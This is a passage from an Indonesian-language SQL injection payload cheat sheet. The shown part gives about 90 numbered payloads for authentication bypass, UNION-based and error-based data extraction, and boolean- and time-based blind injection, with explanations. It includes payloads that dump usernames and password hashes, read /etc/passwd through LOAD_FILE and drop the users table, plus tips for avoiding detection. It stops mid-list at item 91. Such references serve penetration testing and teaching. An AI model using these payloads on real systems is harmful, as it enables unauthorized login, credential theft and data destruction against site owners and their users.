# 100+ Payload SQL Injection

## Daftar Isi
1. [Konsep Dasar & Prinsip SQL Injection](#konsep-dasar--prinsip-sql-injection)
2. [Authentication Bypass (1-20)](#authentication-bypass-1-20)
3. [Union-Based Injection (21-40)](#union-based-injection-21-40)
4. [Error-Based Injection (41-60)](#error-based-injection-41-60)
5. [Blind SQL - Boolean Based (61-80)](#blind-sql---boolean-based-61-80)
6. [Blind SQL - Time Based (81-100)](#blind-sql---time-based-81-100)
7. [Out-of-Band & Advanced (101-120)](#out-of-band--advanced-101-120)
8. [Database-Specific Payload (121-140)](#database-specific-payload-121-140)
9. [WAF Bypass Techniques (141-160)](#waf-bypass-techniques-141-160)
10. [Real-World Scenarios & Mitigation](#real-world-scenarios--mitigation)

---

## Konsep Dasar & Prinsip SQL Injection

### Apa itu SQL Injection?
SQL Injection adalah kerentanan keamanan yang memungkinkan penyerang mengintervensi query SQL yang dieksekusi oleh aplikasi web dengan menyuntikkan kode SQL berbahaya melalui input pengguna.

### Bagaimana Terjadi?
```
Input User: admin' OR '1'='1
Query Asli: SELECT * FROM users WHERE username='[input]' AND password='[input]'
Query Hasil: SELECT * FROM users WHERE username='admin' OR '1'='1' AND password='anything'
Hasil: Login berhasil tanpa password yang valid karena '1'='1' selalu TRUE
```

### Tipe-Tipe SQL Injection:
1. **In-band SQLi (Classic)**
   - Union-based
   - Error-based
2. **Blind SQLi**
   - Boolean-based
   - Time-based
3. **Out-of-band SQLi**
   - DNS exfiltration
   - HTTP requests

---

## Authentication Bypass (1-20)

### 1. Basic OR Bypass
```sql
' OR '1'='1
```
**Penjelasan Detail:**
- **Single quote (')**: Menutup string literal dalam SQL
- **OR**: Operator logika yang membuat seluruh kondisi TRUE jika salah satu bagian TRUE
- **'1'='1'**: Ekspresi yang selalu bernilai TRUE
- **Mekanisme**: Memanipulasi kondisi WHERE clause menjadi selalu TRUE

**Contoh Implementasi:**
```sql
-- Query Original
SELECT * FROM users WHERE username='admin' AND password='secret123'

-- Setelah Injection
SELECT * FROM users WHERE username='admin' AND password='' OR '1'='1'

-- Evaluasi:
-- (username='admin' AND password='') OR ('1'='1')
-- FALSE OR TRUE = TRUE
-- Hasil: Mengembalikan semua rows dari tabel users
```

### 2. Comment-Based Bypass
```sql
admin'-- 
admin'# 
admin'/*
```
**Penjelasan Detail:**
- **-- (double dash)**: Single-line comment di SQL
- **# (hash)**: Single-line comment di MySQL
- **/* */ (slash-asterisk)**: Multi-line comment
- **Mekanisme**: Mengabaikan sisa query setelah komentar

**Contoh PHP Vulnerable:**
```php
// Kode vulnerable
$username = $_POST['username'];
$password = $_POST['password'];
$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";

// Input: admin'--
// Query menjadi:
SELECT * FROM users WHERE username='admin'--' AND password='anything'
// Bagian setelah -- diabaikan
// Efektif: SELECT * FROM users WHERE username='admin'
```

### 3. OR dengan Boolean Expression
```sql
' OR 1=1--
' OR 2>1--
' OR 5-4=1--
```
**Penjelasan Detail:**
- **1=1**: Ekspresi matematika yang selalu TRUE
- **2>1**: TRUE karena 2 lebih besar dari 1
- **5-4=1**: TRUE karena 5-4 hasilnya 1
- **Variasi**: Ekspresi matematika apapun yang hasilnya TRUE

### 4. Menggunakan LIKE Operator
```sql
' OR username LIKE '%admin%'--
```
**Penjelasan Detail:**
- **LIKE**: Operator untuk pattern matching
- **%**: Wildcard yang cocok dengan nol atau lebih karakter
- **'%admin%'**: Mencocokkan string yang mengandung 'admin'
- **Berguna**: Ketika tidak tahu username pasti

### 5. Nested Parentheses Bypass
```sql
') OR ('1'='1
```
**Penjelasan Detail:**
- **Parentheses ()**: Mengelompokkan kondisi logika
- **Digunakan**: Ketika query asli menggunakan parentheses

**Contoh:**
```sql
-- Query asli mungkin:
SELECT * FROM users WHERE (username='$user' AND password='$pass')

-- Dengan payload:
SELECT * FROM users WHERE (username='admin') OR ('1'='1' AND password='anything')
-- Evaluasi: (FALSE) OR (TRUE AND FALSE) = FALSE OR FALSE = FALSE
-- Perbaikan payload: ') OR ('1'='1')--
SELECT * FROM users WHERE (username='admin') OR ('1'='1')--' AND password='anything')
```

### 6. IS NULL/IS NOT NULL Bypass
```sql
' OR username IS NOT NULL--
' OR password IS NULL--
```
**Penjelasan Detail:**
- **IS NOT NULL**: TRUE jika kolom tidak berisi NULL
- **IS NULL**: TRUE jika kolom berisi NULL
- **Asumsi**: Kolom username biasanya tidak NULL

### 7. EXISTS Subquery Bypass
```sql
' OR EXISTS(SELECT * FROM users WHERE username='admin')--
```
**Penjelasan Detail:**
- **EXISTS**: Mengembalikan TRUE jika subquery mengembalikan minimal 1 row
- **Subquery**: Mengeksekusi query dalam query
- **Verifikasi**: Memastikan user 'admin' ada sebelum bypass

### 8. Time-Based Auth Bypass
```sql
' OR IF(1=1,SLEEP(5),0)--
```
**Penjelasan Detail:**
- **IF()**: Fungsi conditional di MySQL
- **SLEEP(5)**: Menunda eksekusi 5 detik
- **Mekanisme**: Response delay menunjukkan vulnerability

### 9. Case-Insensitive Bypass
```sql
' Or '1'='1
' oR '1'='1
' OR '1'='1
```
**Penjelasan Detail:**
- **Keywords SQL** tidak case-sensitive
- **Bypass filter** yang melakukan case-sensitive matching
- **or, OR, Or, oR** semua valid

### 10. Mathematical Expression Bypass
```sql
' OR 1 IN (1,2,3)--
' OR 10 BETWEEN 5 AND 15--
```
**Penjelasan Detail:**
- **IN**: Mengecek apakah nilai ada dalam list
- **BETWEEN**: Mengecek apakah nilai dalam range
- **Always TRUE expressions**

### 11. String Concatenation Bypass
```sql
' OR '1'='1' '1
```
**Penjelasan Detail:**
- **String concatenation**: '1'='1' '1' sama dengan '1'='11'
- **Trik**: Menyembunyikan payload dengan spasi

### 12. Using @ Variables
```sql
' OR @var:=1--
```
**Penjelasan Detail:**
- **@var**: User-defined variable di MySQL
- **:=**: Assignment operator
- **@var:=1**: Mengassign nilai 1 ke variable @var, selalu TRUE

### 13. Hexadecimal Bypass
```sql
' OR 0x31=0x31--
```
**Penjelasan Detail:**
- **0x31**: Hexadecimal untuk angka '1' (ASCII 49)
- **0x31=0x31**: TRUE karena sama
- **Bypass**: Filter yang hanya cek string literal

### 14. Using || Operator
```sql
' || '1'='1
```
**Penjelasan Detail:**
- **||**: Logical OR di beberapa database (Oracle, PostgreSQL)
- **Alternatif**: Untuk database yang tidak support OR keyword

### 15. Comment dalam Middle
```sql
'/*comment*/OR/*comment*/'1'='1
```
**Penjelasan Detail:**
- **Inline comments**: Menyembunyikan payload dari WAF
- **/*comment*/**: Diabaikan oleh parser SQL
- **Bypass**: Filter yang mencari pola "OR '1'='1"

### 16. Multiple Statement Bypass
```sql
'; DROP TABLE users; --
```
**Penjelasan Detail:**
- **Semicolon (;)**: Statement terminator
- **DROP TABLE**: Menghapus tabel
- **Hanya bekerja** jika database mendukung multiple statements

### 17. UNION-Based Bypass
```sql
' UNION SELECT * FROM users WHERE '1'='1
```
**Penjelasan Detail:**
- **UNION**: Menggabungkan hasil dua SELECT statements
- **Bagian pertama**: SELECT normal (mungkin mengembalikan 0 rows)
- **Bagian kedua**: SELECT dengan kondisi selalu TRUE

### 18. WITH Clause Bypass (CTE)
```sql
'; WITH cte AS (SELECT * FROM users) SELECT * FROM cte WHERE '1'='1
```
**Penjelasan Detail:**
- **WITH**: Common Table Expression (CTE)
- **cte**: Temporary result set
- **Advanced technique** untuk complex queries

### 19. USING Keyword Bypass
```sql
' OR '1' USING utf8)='1
```
**Penjelasan Detail:**
- **USING**: Clause untuk specify character set
- **utf8**: Character set
- **Uncommon syntax** untuk bypass filter

### 20. DIV Operator Bypass
```sql
' OR 1 DIV 1=1--
```
**Penjelasan Detail:**
- **DIV**: Integer division operator
- **1 DIV 1**: Hasilnya 1
- **1=1**: TRUE
- **Alternative** untuk / operator

---

## Union-Based Injection (21-40)

### 21. Basic UNION untuk Determine Columns
```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
```
**Penjelasan Detail:**
- **NULL**: Placeholder untuk semua tipe data
- **Trial and error**: Increment NULL hingga tidak error
- **Error**: "The used SELECT statements have a different number of columns"

**Proses Step-by-Step:**
```sql
1. ' UNION SELECT NULL--           ← Error (1 kolom vs 3 kolom)
2. ' UNION SELECT NULL,NULL--      ← Error (2 kolom vs 3 kolom)  
3. ' UNION SELECT NULL,NULL,NULL-- ← Success! (3 kolom sama)
```

### 22. UNION dengan Number Placeholders
```sql
' UNION SELECT 1,2,3--
```
**Penjelasan Detail:**
- **Angka 1,2,3**: Menunjukkan posisi kolom
- **Output di halaman**: Angka yang muncul menunjukkan kolom yang vulnerable
- **Contoh**: Jika angka "2" muncul, kolom kedua bisa untuk data extraction

### 23. Extract Database Version
```sql
' UNION SELECT @@version,NULL,NULL--
```
**Penjelasan Detail:**
- **@@version**: System variable di MySQL/MariaDB
- **NULL**: Placeholder untuk kolom lain
- **Output contoh**: "10.3.29-MariaDB"

### 24. Current Database Name
```sql
' UNION SELECT database(),NULL,NULL--
```
**Penjelasan Detail:**
- **database()**: Function yang return nama database saat ini
- **Pentahapan exploit**:
  1. Cari jumlah kolom
  2. Tentukan kolom yang vulnerable
  3. Extract database name
  4. Extract table names
  5. Extract column names
  6. Extract data

### 25. Current User & Host
```sql
' UNION SELECT user(),@@hostname,NULL--
```
**Penjelasan Detail:**
- **user()**: Mengembalikan 'username@hostname'
- **@@hostname**: Hostname server database
- **Informasi penting** untuk privilege escalation

### 26. List All Databases
```sql
' UNION SELECT schema_name,NULL FROM information_schema.schemata--
```
**Penjelasan Detail:**
- **information_schema.schemata**: System table berisi semua databases
- **schema_name**: Kolom dengan nama database
- **Hasil**: mysql, information_schema, performance_schema, app_db, dll

### 27. List Tables dalam Current Database
```sql
' UNION SELECT table_name,NULL FROM information_schema.tables 
WHERE table_schema=database()--
```
**Penjelasan Detail:**
- **WHERE table_schema=database()**: Filter hanya tables di database saat ini
- **table_name**: Nama tabel
- **Contoh output**: users, products, orders, logs

### 28. List Columns dari Specific Table
```sql
' UNION SELECT column_name,NULL FROM information_schema.columns 
WHERE table_name='users'--
```
**Penjelasan Detail:**
- **information_schema.columns**: System table berisi semua kolom
- **WHERE table_name='users'**: Filter untuk table 'users'
- **Hasil**: id, username, password, email, created_at, dll

### 29. Dump Data dari Table
```sql
' UNION SELECT username,password FROM users--
```
**Penjelasan Detail:**
- **Asumsi**: Sudah tahu struktur table (2 kolom: username, password)
- **Langsung extract**: Data sensitif
- **Hash passwords**: Biasanya MD5, SHA1, bcrypt

### 30. Concatenate Multiple Columns
```sql
' UNION SELECT NULL,CONCAT(username,':',password) FROM users--
```
**Penjelasan Detail:**
- **CONCAT()**: Menggabungkan multiple strings
- **Pemisah**: ':' untuk memisahkan username dan password
- **Hex alternative**: `CONCAT(username,0x3a,password)` (0x3a = ':')

### 31. Group Concatenation untuk All Data
```sql
' UNION SELECT NULL,GROUP_CONCAT(username,0x3a,password) FROM users--
```
**Penjelasan Detail:**
- **GROUP_CONCAT()**: Menggabungkan semua rows menjadi satu string
- **Separator default**: Koma (,)
- **Hasil**: "admin:hash1,user1:hash2,user2:hash3"

### 32. Conditional Data Extraction
```sql
' UNION SELECT username,password FROM users WHERE is_admin=1--
```
**Penjelasan Detail:**
- **WHERE is_admin=1**: Hanya ambil admin users
- **Targeted extraction**: Hanya data yang penting

### 33. Limit untuk Avoid Detection
```sql
' UNION SELECT username,password FROM users LIMIT 0,1--
```
**Penjelasan Detail:**
- **LIMIT 0,1**: Ambil 1 row mulai dari row 0
- **Stealth technique**: Ambil data sedikit demi sedikit
- **Iterate**: LIMIT 1,1 → LIMIT 2,1 → dst

### 34. Order by untuk Column Detection
```sql
' ORDER BY 1--  ← Normal
' ORDER BY 2--  ← Normal  
' ORDER BY 3--  ← Normal
' ORDER BY 4--  ← ERROR! berarti ada 3 kolom
```
**Penjelasan Detail:**
- **ORDER BY n**: Mengurutkan berdasarkan kolom ke-n
- **Error saat ORDER BY 4**: "Unknown column '4' in 'order clause'"
- **Metode alternatif** untuk menentukan jumlah kolom

### 35. Casting Data Types
```sql
' UNION SELECT CAST(@@version AS CHAR),NULL--
```
**Penjelasan Detail:**
- **CAST()**: Mengubah tipe data
- **AS CHAR**: Convert ke string
- **Berguna**: Ketika kolom mengharapkan tipe data tertentu

### 36. Using Information Functions
```sql
' UNION SELECT @@version_comment,@@version_compile_os--
```
**Penjelasan Detail:**
- **@@version_comment**: Komentar versi (e.g., "MariaDB Server")
- **@@version_compile_os**: OS yang digunakan compile MySQL
- **Fingerprinting**: Informasi detail tentang environment

### 37. File Read via UNION
```sql
' UNION SELECT NULL,LOAD_FILE('/etc/passwd')--
```
**Penjelasan Detail:**
- **LOAD_FILE()**: Membaca file dari filesystem
- **/etc/passwd**: File system users di Linux
- **Requires**: FILE privilege dan path yang valid

### 38. String Aggregation SQL Server
```sql
' UNION SELECT NULL,STRING_AGG(username,',') FROM users--
```
**Penjelasan Detail:**
- **STRING_AGG()**: SQL Server equivalent dari GROUP_CONCAT
- **', '**: Separator
- **SQL Server specific**

### 39. FOR XML PATH SQL Server
```sql
' UNION SELECT NULL,username+',' FROM users FOR XML PATH('')--
```
**Penjelasan Detail:**
- **FOR XML PATH('')**: Technique untuk string concatenation di SQL Server
- **username+','**: Concatenate username dengan koma
- **Legacy technique** untuk versi sebelum SQL Server 2017

### 40. Dual Table Oracle
```sql
' UNION SELECT banner,NULL FROM v$version--
```
**Penjelasan Detail:**
- **FROM v$version**: System view di Oracle untuk versi
- **banner**: Kolom dengan informasi versi
- **Oracle specific** syntax

---

## Error-Based Injection (41-60)

### 41. Type Conversion Error
```sql
' AND 1=CAST(@@version AS INT)--
```
**Penjelasan Detail:**
- **CAST(@@version AS INT)**: Mencoba mengubah string versi ke integer
- **Error**: "Conversion failed when converting the varchar value '10.3.29-MariaDB' to data type int"
- **Data leakage**: Versi muncul di error message

### 42. XPATH Error - extractvalue()
```sql
' AND extractvalue(1,concat(0x7e,@@version,0x7e))--
```
**Penjelasan Detail:**
- **extractvalue()**: XML function di MySQL
- **0x7e**: Hexadecimal untuk tilde (~)
- **concat(0x7e,@@version,0x7e)**: Hasilnya "~10.3.29-MariaDB~"
- **Error**: "XPATH syntax error: '~10.3.29-MariaDB~'"
- **Mekanisme**: XPATH error menampilkan string yang kita kontrol

### 43. XPATH Error - updatexml()
```sql
' AND updatexml(1,concat(0x7e,@@version,0x7e),1)--
```
**Penjelasan Detail:**
- **updatexml()**: XML function alternatif
- **Parameter 1**: XML target
- **Parameter 2**: XPath expression (berisi data kita)
- **Parameter 3**: New value
- **Error serupa**: Menampilkan data dalam error message

### 44. Double Query Error - floor() + rand()
```sql
' AND (SELECT 1 FROM (SELECT count(*),concat(@@version,floor(rand(0)*2))x 
FROM information_schema.tables GROUP BY x)a)--
```
**Penjelasan Detail:**
- **rand(0)**: Random dengan seed 0 (deterministic)
- **floor(rand(0)*2)**: Selalu menghasilkan sequence 0,1,1,0,1,1...
- **GROUP BY x**: Cause duplicate key error
- **Error**: "Duplicate entry '10.3.29-MariaDB1' for key 'group_key'"
- **Data muncul** sebelum angka 1 (0 atau 1 dari floor(rand(0)*2))

### 45. Exp() Overflow Error
```sql
' AND exp(~(SELECT * FROM (SELECT @@version)a))--
```
**Penjelasan Detail:**
- **exp()**: Exponential function (e^x)
- **~**: Bitwise NOT
- **~(SELECT @@version)**: Hasilnya sangat besar negative number
- **exp(very large number)**: Overflow
- **Error**: "DOUBLE value is out of range"
- **Indirect**: Tidak menampilkan data langsung di error

### 46. Geometry Function Error
```sql
' AND geometrycollection((SELECT * FROM (SELECT * FROM (SELECT @@version)a)b))--
```
**Penjelasan Detail:**
- **geometrycollection()**: Spatial function
- **Nested subqueries**: Untuk avoid syntax errors
- **Error**: Biasanya menampilkan parameter yang diberikan

### 47. MultiPoint Error
```sql
' AND multipoint((SELECT * FROM (SELECT * FROM (SELECT @@version)a)b))--
```

### 48. Polygon Error
```sql
' AND polygon((SELECT * FROM (SELECT * FROM (SELECT @@version)a)b))--
```

### 49. MultiPolygon Error
```sql
' AND multipolygon((SELECT * FROM (SELECT * FROM (SELECT @@version)a)b))--
```

### 50. LineString Error
```sql
' AND linestring((SELECT * FROM (SELECT * FROM (SELECT @@version)a)b))--
```

**Kesamaan 47-50**: Semua spatial functions yang error ketika diberikan parameter bukan geometry.

### 51. GTID Subset Error
```sql
' AND gtid_subset(@@version,1)--
```
**Penjelasan Detail:**
- **gtid_subset()**: Function untuk Global Transaction ID
- **@@version**: Parameter pertama (bukan GTID)
- **1**: Parameter kedua
- **Error**: "Incorrect parameter type"

### 52. JSON Function Error
```sql
' AND JSON_OBJECT('a',@@version)--
```
**Penjelasan Detail:**
- **JSON_OBJECT()**: Membuat JSON object
- **'a'**: Key
- **@@version**: Value
- **Error**: Bergantung konteks penggunaan

### 53. NAME_CONST Duplicate Error
```sql
' AND (SELECT * FROM (SELECT NAME_CONST(@@version,0),NAME_CONST(@@version,0))a)--
```
**Penjelasan Detail:**
- **NAME_CONST()**: Membuat named constant (biasanya untuk replication)
- **NAME_CONST(@@version,0)**: Constant dengan nama = @@version, value = 0
- **Duplicate column names**: Error karena dua kolom dengan nama sama
- **Error**: "Duplicate column name '10.3.29-MariaDB'"

### 54. Extract Table Names via Error
```sql
' AND updatexml(1,concat(0x7e,(SELECT table_name FROM information_schema.tables 
WHERE table_schema=database() LIMIT 0,1),0x7e),1)--
```
**Penjelasan Detail:**
- **LIMIT 0,1**: Ambil table pertama
- **Iterate**: Ganti LIMIT 1,1 untuk table kedua, dst
- **Automation**: Bisa dengan script untuk ambil semua tables

### 55. Extract Column Names via Error
```sql
' AND extractvalue(1,concat(0x7e,(SELECT column_name FROM information_schema.columns 
WHERE table_name='users' LIMIT 0,1),0x7e))--
```

### 56. Extract Data via Error
```sql
' AND updatexml(1,concat(0x7e,(SELECT CONCAT(username,0x3a,password) FROM users 
LIMIT 0,1),0x7e),1)--
```

### 57. Using ST_LatFromGeoHash()
```sql
' AND ST_LatFromGeoHash(@@version)--
```
**Penjelasan Detail:**
- **ST_LatFromGeoHash()**: Spatial function MySQL 5.7+
- **Mengambil latitude** dari GeoHash string
- **@@version**: Bukan GeoHash valid
- **Error**: "Incorrect parameter"

### 58. Using ST_LongFromGeoHash()
```sql
' AND ST_LongFromGeoHash(@@version)--
```

### 59. Division by Zero Conditional
```sql
' AND 1/(SELECT CASE WHEN (ASCII(SUBSTRING(database(),1,1))=100) THEN 1 ELSE 0 END)--
```
**Penjelasan Detail:**
- **1/0**: Division by zero error
- **CASE**: Conditional
- **Error hanya jika**: Kondisi FALSE (hasil CASE = 0)
- **No error jika**: Kondisi TRUE (hasil CASE = 1, 1/1 = 1)

### 60. Using RLIKE Error
```sql
' AND 1=1 RLIKE (SELECT (CASE WHEN (1=1) THEN 1 ELSE 0x28 END))--
```
**Penjelasan Detail:**
- **RLIKE**: Regular expression
- **0x28**: '(' (invalid dalam regex jika tidak dipaired)
- **Error jika**: Kondisi FALSE (RLIKE mendapat '(' tanpa ')')

---

## Blind SQL - Boolean Based (61-80)

### 61. Basic Boolean Test
```sql
' AND 1=1--  ← Normal page (TRUE)
' AND 1=2--  ← Error/blank page (FALSE)
```
**Penjelasan Detail:**
- **Prinsip**: Perbedaan response berdasarkan kondisi boolean
- **TRUE (1=1)**: Query valid, aplikasi menampilkan konten normal
- **FALSE (1=2)**: Query mungkin mengembalikan 0 rows, halaman berbeda
- **Indikasi**: Vulnerability jika ada perbedaan response

### 62. Length of Database Name
```sql
' AND LENGTH(database())=1--
' AND LENGTH(database())=2--
...
' AND LENGTH(database())=8--  ← Normal page, berarti panjang 8
```
**Penjelasan Detail:**
- **LENGTH()**: Fungsi untuk panjang string
- **Binary search algorithm** lebih efisien:
```sql
' AND LENGTH(database())>5--  ← True
' AND LENGTH(database())>8--  ← False (berarti ≤8)
' AND LENGTH(database())>6--  ← True
' AND LENGTH(database())>7--  ← False (berarti ≤7)
' AND LENGTH(database())=7--  ← True (panjang=7)
```

### 63. Character Extraction - SUBSTRING()
```sql
' AND SUBSTRING(database(),1,1)='a'--
```
**Penjelasan Detail:**
- **SUBSTRING(string, start, length)**: Ambil substring
- **start=1**: Karakter pertama
- **length=1**: Satu karakter
- **Alphabet brute force**: Coba 'a' sampai 'z', 'A'-'Z', '0'-'9', '_'

### 64. ASCII-Based Extraction
```sql
' AND ASCII(SUBSTRING(database(),1,1))=97--  ← 'a' = ASCII 97
```
**Penjelasan Detail:**
- **ASCII()**: Return kode ASCII karakter
- **Binary search** lebih cepat daripada brute force:
```sql
-- Cek range 0-255
' AND ASCII(SUBSTRING(database(),1,1))>128--  ← False (berarti ≤128)
' AND ASCII(SUBSTRING(database(),1,1))>64--   ← True (berarti 65-128)
' AND ASCII(SUBSTRING(database(),1,1))>96--   ← True (berarti 97-128)
' AND ASCII(SUBSTRING(database(),1,1))>112--  ← False (berarti 97-112)
' AND ASCII(SUBSTRING(database(),1,1))>104--  ← False (berarti 97-104)
' AND ASCII(SUBSTRING(database(),1,1))>100--  ← True (berarti 101-104)
' AND ASCII(SUBSTRING(database(),1,1))>102--  ← False (berarti 101-102)
' AND ASCII(SUBSTRING(database(),1,1))=101--  ← True (karakter 'e')
```
**Hanya perlu 8 query** (log₂(256) = 8) vs 62 query brute force

### 65. Check Table Existence
```sql
' AND (SELECT COUNT(*) FROM information_schema.tables 
WHERE table_schema=database() AND table_name='users')=1--
```
**Penjelasan Detail:**
- **COUNT(*)**: Jumlah rows yang match
- **=1**: Table 'users' ada tepat 1
- **>0**: Table 'users' ada (mungkin lebih dari 1)
- **Proses enumeration**:
  1. Cek common table names: users, admin, accounts, members
  2. Jika tidak ada, brute force dengan dictionary

### 66. Check Column Existence
```sql
' AND (SELECT COUNT(*) FROM information_schema.columns 
WHERE table_name='users' AND column_name='password')=1--
```

### 67. Bit-by-Bit Extraction
```sql
' AND (SELECT ASCII(SUBSTRING(password,1,1)) FROM users 
WHERE username='admin')&1=1--
```
**Penjelasan Detail:**
- **&**: Bitwise AND operator
- **&1**: Mengecek least significant bit (bit 0)
- **8 bits per karakter** = 8 queries per karakter
- **Proses**:
```
ASCII('A') = 65 = Binary 01000001
Bit 0: 65 & 1 = 1      (TRUE)
Bit 1: 65 & 2 = 0      (FALSE)  
Bit 2: 65 & 4 = 0      (FALSE)
Bit 3: 65 & 8 = 0      (FALSE)
Bit 4: 65 & 16 = 0     (FALSE)
Bit 5: 65 & 32 = 0     (FALSE)
Bit 6: 65 & 64 = 1     (TRUE)
Bit 7: 65 & 128 = 0    (FALSE)

Reconstruct: 01000001 = 65 = 'A'
```

### 68. LIKE with Wildcards
```sql
' AND database() LIKE 'a%'--      ← Dimulai dengan 'a'
' AND database() LIKE '_p%'--     ← Karakter kedua 'p'
' AND database() LIKE '%admin%'-- ← Mengandung 'admin'
```

### 69. REGEXP Pattern Matching
```sql
' AND database() REGEXP '^[a-z]'--      ← Dimulai huruf kecil
' AND database() REGEXP '^[0-9]'--      ← Dimulai angka
' AND database() REGEXP '^[a-z]{3}'--   ← Tiga huruf kecil pertama
```

### 70. MID() Function (Alternative SUBSTRING)
```sql
' AND MID(@@version,1,1)='5'--
' AND MID(database(),2,1)='b'--  ← Karakter kedua
```

### 71. LEFT() dan RIGHT()
```sql
' AND LEFT(database(),3)='app'--     ← Tiga karakter pertama
' AND RIGHT(database(),3)='db'--     ← Tiga karakter terakhir
```

### 72. IF() Function
```sql
' AND IF(ASCII(SUBSTRING(database(),1,1))=100,1,0)=1--
```
**Penjelasan Detail:**
- **IF(condition, true_value, false_value)**
- **1=1**: Jika kondisi TRUE, ekspresi menjadi 1=1 (TRUE)
- **0=1**: Jika kondisi FALSE, ekspresi menjadi 0=1 (FALSE)

### 73. CASE Statement
```sql
' AND CASE WHEN ASCII(SUBSTRING(database(),1,1))=100 THEN 1 ELSE 0 END=1--
```
**Penjelasan Detail:**
- **Standard SQL** (lebih portable dari IF())
- **CASE WHEN**: Conditional expression
- **THEN/ELSE**: Return values berdasarkan kondisi

### 74. EXISTS Subquery
```sql
' AND EXISTS(SELECT * FROM users WHERE username='admin' 
AND SUBSTRING(password,1,1)='a')--
```

### 75. Comparing Hashes
```sql
' AND (SELECT password FROM users WHERE username='admin')='5f4dcc3b5aa765d61d8327deb882cf99'--
```
**Penjelasan Detail:**
- **Hash comparison**: Langsung compare hash password
- **MD5('password')** = '5f4dcc3b5aa765d61d8327deb882cf99'
- **Berguna**: Jika sudah punya hash dari breach sebelumnya

### 76. IN() Operator
```sql
' AND 'a' IN (SELECT SUBSTRING(database(),1,1))--
' AND 100 IN (SELECT ASCII(SUBSTRING(database(),1,1)))--
```

### 77. BETWEEN Operator
```sql
' AND ASCII(SUBSTRING(database(),1,1)) BETWEEN 97 AND 122-- ← a-z
```

### 78. String Comparison
```sql
' AND database() = 'appdb'--
' AND database() < 'm'--  ← Alphabetically before 'm'
```

### 79. Using CHAR()
```sql
' AND SUBSTRING(database(),1,1)=CHAR(97)--  ← CHAR(97) = 'a'
```

### 80. CONCAT dalam Condition
```sql
' AND CONCAT('a',SUBSTRING(database(),1,1))='ab'-- ← Jika karakter kedua 'b'
```

---

## Blind SQL - Time Based (81-100)

### 81. Basic SLEEP() - MySQL
```sql
' AND SLEEP(5)--
```
**Penjelasan Detail:**
- **SLEEP(seconds)**: Menunda eksekusi
- **Response time**: Jika halaman loading 5+ detik, berarti vulnerable
- **False positive**: Network latency, server load

### 82. Conditional SLEEP
```sql
' AND IF(ASCII(SUBSTRING(database(),1,1))=100,SLEEP(5),0)--
```
**Penjelasan Detail:**
- **Conditional execution**: Sleep hanya jika kondisi TRUE
- **Karakter 'd'**: ASCII 100
- **Mekanisme**:
  - Jika karakter pertama database = 'd' → SLEEP(5) → Delay 5 detik
  - Jika tidak → 0 → No delay

### 83. BENCHMARK() Delay
```sql
' AND IF(1=1,BENCHMARK(10000000,MD5('test')),0)--
```
**Penjelasan Detail:**
- **BENCHMARK(count, expr)**: Mengeksekusi expr berkali-kali
- **MD5('test')**: CPU-intensive function
- **10000000**: 10 juta iterasi, menyebabkan delay signifikan
- **Keuntungan**: Tidak bergantung pada SLEEP() privilege

### 84. Cartesian Product Delay
```sql
' AND (SELECT COUNT(*) FROM information_schema.columns A, 
information_schema.columns B, information_schema.columns C)--
```
**Penjelasan Detail Lengkap:**

**Apa itu Cartesian Product?**
- Juga disebut "cross join"
- Menggabungkan setiap row dari table A dengan setiap row dari table B
- Hasil: |A| × |B| rows

**Contoh Sederhana:**
```sql
Table A: 3 rows (a1, a2, a3)
Table B: 4 rows (b1, b2, b3, b4)

Cartesian Product: 3 × 4 = 12 rows
(a1,b1), (a1,b2), (a1,b3), (a1,b4)
(a2,b1), (a2,b2), (a2,b3), (a2,b4)  
(a3,b1), (a3,b2), (a3,b3), (a3,b4)
```

**Mengapa information_schema.columns?**
- `information_schema.columns` berisi metadata semua kolom di database
- Biasanya memiliki 100+ rows (tergantung jumlah tabel)
- Cartesian product dari 3 tables: 100 × 100 × 100 = 1,000,000 rows
- Query 1 juta rows membutuhkan waktu signifikan (beberapa detik)

**Step-by-Step Mekanisme:**
```sql
1. information_schema.columns A: ≈100 rows
2. information_schema.columns B: ≈100 rows  
3. information_schema.columns C: ≈100 rows
4. Cartesian Product: 100 × 100 × 100 = 1,000,000 rows
5. COUNT(*): Harus menghitung semua 1 juta rows
6. Hasil: Delay beberapa detik
```

**Implementasi dalam Blind SQLi:**
```sql
-- Cek apakah karakter pertama database = 'a'
' AND IF(
    ASCII(SUBSTRING(database(),1,1))=97,
    (SELECT COUNT(*) FROM information_schema.columns A, 
     information_schema.columns B, information_schema.columns C),
    0
)--
```

**Analisis Response Time:**
- **Jika karakter = 'a' (ASCII 97)**: 
  - Kondisi TRUE
  - Eksekusi heavy query (1+ detik delay)
  - Response time tinggi
  
- **Jika karakter ≠ 'a'**: 
  - Kondisi FALSE  
  - Return 0 (no delay)
  - Response time normal

**Keuntungan:**
1. Tidak butuh SLEEP() privilege
2. Work di berbagai MySQL versions
3. Reliably menyebabkan delay

**Kerugian:**
1. Meningkatkan load database
2. Bisa terdeteksi oleh monitoring
3. Tidak konsisten (tergantung server load)

### 85. pg_sleep() - PostgreSQL
```sql
' AND pg_sleep(5)--
' AND CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
```

### 86. WAITFOR DELAY - SQL Server
```sql
'; WAITFOR DELAY '00:00:05'--
'; IF (ASCII(SUBSTRING(db_name(),1,1))=97) WAITFOR DELAY '00:00:05'--
```

### 87. DBMS_LOCK.SLEEP() - Oracle
```sql
' AND DBMS_LOCK.SLEEP(5)=0--
```
**Penjelasan Detail:**
- **DBMS_LOCK**: Package untuk locking mechanism
- **SLEEP()**: Function dalam package
- **=0**: Biasanya return 0 jika sukses

### 88. Heavy Query dengan JOIN
```sql
' AND (SELECT COUNT(*) FROM information_schema.tables A 
JOIN information_schema.tables B 
JOIN information_schema.tables C)--
```

### 89. Using GET_LOCK() - MySQL
```sql
' AND GET_LOCK('sqli',5)--
```
**Penjelasan Detail:**
- **GET_LOCK(str, timeout)**: Mendapatkan named lock
- **'sqli'**: Lock name
- **5**: Timeout dalam detik
- **Blocking**: Jika lock sudah dipegang session lain

### 90. Heavy Mathematical Calculation
```sql
' AND (SELECT EXP(SUM(LOG(ASCII(SUBSTRING(database(),n,1))))) 
FROM (SELECT 1 n UNION SELECT 2 UNION SELECT 3) t)--
```
**Penjelasan Detail:**
- **LOG()**: Natural logarithm
- **EXP()**: Exponential
- **EXP(SUM(LOG(x)))**: Equivalent ke PRODUCT(x)
- **CPU intensive** untuk banyak rows

### 91. Recursive CTE Delay
```sql
